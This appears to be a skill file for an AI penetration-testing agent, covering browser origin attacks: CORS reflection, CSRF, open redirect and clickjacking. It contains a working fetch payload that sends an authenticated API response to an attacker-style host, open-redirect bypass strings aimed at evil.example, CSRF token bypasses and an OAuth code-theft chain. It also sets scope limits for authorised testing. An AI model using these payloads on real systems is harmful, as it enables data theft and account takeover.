---
phase: "assess→exploit"
name: web-origin
description: "Invoke this skill when the browser's origin model is the weakness: CORS misconfiguration that lets another origin read authenticated data, CSRF on a state-changing endpoint, an open redirect usable to leak OAuth codes or API tokens, or clickjacking of a privileged action. It carries the origin-reflection probe, the CSRF conditions and bypasses, the redirect allowlist bypasses, and the cross-origin page that proves the read."
---

# Origin rails: CORS, CSRF, open redirect, framing

The browser's boundary is origin, and every rail here is a way that boundary is drawn wrong. Each runs
five beats — **fires, detect, decide, exploit, prove** — and inherits `operator-protocol`. The proof is
a page **we host** acting cross-origin in a browser we control, never a curl with a forged header.

## Boundaries

- The cross-origin page is served from an origin we own; the victim session is **our second identity**.
- CSRF and clickjacking proofs act on **our own** object, never a stranger's.
- OAuth/token leaks: the code or token is redeemed once to prove it works, then dropped.
- Framing defaults to `no` for third-party pages; we frame only our own account's page.

## Rail 1. CORS misconfiguration

**Fires.** An API responds with `Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials:
true`; the app is a SPA calling the API from another subdomain.

**Detect — four probes, each one request.**

```
Origin: https://evil.example          -> ACAO: https://evil.example   ? (reflection)
Origin: null                          -> ACAO: null                   ? (sandboxed iframe / data: URL)
Origin: https://target.example.evil.example -> reflected ?            (suffix match)
Origin: https://sub.target.example    -> reflected ?                   (trusts all subdomains)
```

Then the credential check: the same request **with the victim's cookie** and
`Access-Control-Allow-Credentials: true`. The control is the same request with an untrusted origin
returning no ACAO.

**Decide.** Reflection + credentials = read primitive. Reflection without credentials = read only if the
data is public. `*` with credentials is invalid by spec — a site sending it is broken, not exploitable.
A preflight that allows any method/header widens it.

**Exploit.** One page on our origin:

```html
<script>
fetch('https://api.target/me', {credentials:'include'})
  .then(r=>r.text()).then(t=>fetch('https://ours.example/c?d='+encodeURIComponent(t)));
</script>
```

**Prove.** The captured body printed in our listener log — a field only the victim session can see
(e-mail, balance, token). The artefact is the request pair plus the captured JSON, not "ACAO reflected".

## Rail 2. CSRF

Rail shared with `web-access-control` (identity-level context there); the mechanics live here.

**Fires.** Only where three conditions align: a state change, **ambient cookie auth** (not a bearer
header), and no token bound to the session.

**Detect — in this order.** Remove the token · another session's token · a token from a different
endpoint · a one-character mutation · an empty value · token in a header when checked in body (and the
reverse). Then `Origin`/`Referer` omitted, forged, and `null`. Then the method: does `POST` work as
`GET`, `PUT`, or `multipart/form-data`/`text/plain` (form-compatible, no preflight)?

**Decide.** A session-bound token is a control. A token merely present, or reusable across sessions, is
not. `SameSite=Lax` blocks cross-site `POST`, not top-level `GET` navigation — a state change on `GET`
survives. `SameSite=None` plus no token is the full finding.

**Exploit.** An HTML page we host, auto-submitting a form (or a top-level `GET`), loaded by a browser
holding the other identity's cookie.

**Prove.** The state change on **our second account's** object read back after the page ran, plus the
request seen by the target with `Origin: https://ours.example` and the victim cookie. A clean `curl`
without `Origin` proves nothing.

## Rail 3. Open redirect

**Fires.** A parameter that decides where the browser goes next: `next`, `return`, `returnUrl`,
`redirect_uri`, `callback`, `continue`, `dest`, `url`, `goto`, `checkout_url`, `success_url`; login,
logout, OAuth, payment return, unsubscribe, short links, locale switch.

**Detect — the bypass ladder, one request each.**

```
https://evil.example
//evil.example
/\evil.example          \\evil.example
https:evil.example      https:///evil.example
https://target.example@evil.example
https://target.example.evil.example
https://evil.example#@target.example      https://evil.example?target.example
%2f%2fevil.example      %5cevil.example
javascript:alert(1)     (if the sink is a link/href)
```

Also: allowlist by prefix (`target.example.evil.example`), by suffix (`evil-target.example`), by
`startsWith` on the raw string (`target.example.evil.example` passes `startsWith("target.example")`),
and double-encoding (`%252f`).

**Decide — is it impact or a Low?** A redirect that lands on an attacker origin is Low alone. It becomes
High when it carries something: an OAuth `code` in the query after redirect (`redirect_uri` allowlist
bypass → code theft → account takeover), an SSO token in the fragment, a credential-reset token, or a
`Set-Cookie` on the redirected origin. Also SSRF if the server follows the redirect.

**Exploit and prove.** The `302` with `Location: https://evil.example` and, where the chain exists, the
full OAuth round trip: our client is redirected to the target, the target bounces the code to us, we
redeem it and read the victim's (second) account. Prove with the redeemed session, not the redirect.

## Rail 4. Clickjacking

**Fires.** A privileged action reachable by one click, on a page that can be framed: no
`X-Frame-Options`, no CSP `frame-ancestors`, or a header that is present but bypassable
(`ALLOW-FROM` in modern browsers is dead; `SAMEORIGIN` with a subdomain takeover is not).

**Detect.** One request: the response headers, then a local page with an iframe of the target URL. A
rendered frame is the signal; a blank frame is the control.

**Decide.** Frameable + a one-click state change on our own account (email change, delete, transfer,
role grant) = the finding. Frameable + only a login page = Low (login CSRF variant).

**Prove.** Our page, two layers (a decoy over the framed button), the click performed on **our** account,
and the state change read back. Screenshot of the framed page with the click target visible.

## Completion self-check

- `record_coverage` technique: `cors-reflect`, `cors-null`, `csrf-token`, `open-redirect`,
  `clickjacking`.
- Every row carries the control: the same request from a non-trusted origin (CORS), the token enforced
  (CSRF), the plain redirect to a same-origin path (open redirect), the frame refused (clickjacking).
- A ruled-out CORS row quotes the exact ACAO returned for `evil.example`; a ruled-out CSRF row names the
  token check that held.
- Reference material: `pentest/references/hacktricks/pentesting-web/cors-bypass.md`,
  `.../csrf-cross-site-request-forgery.md`, `.../open-redirect.md`.
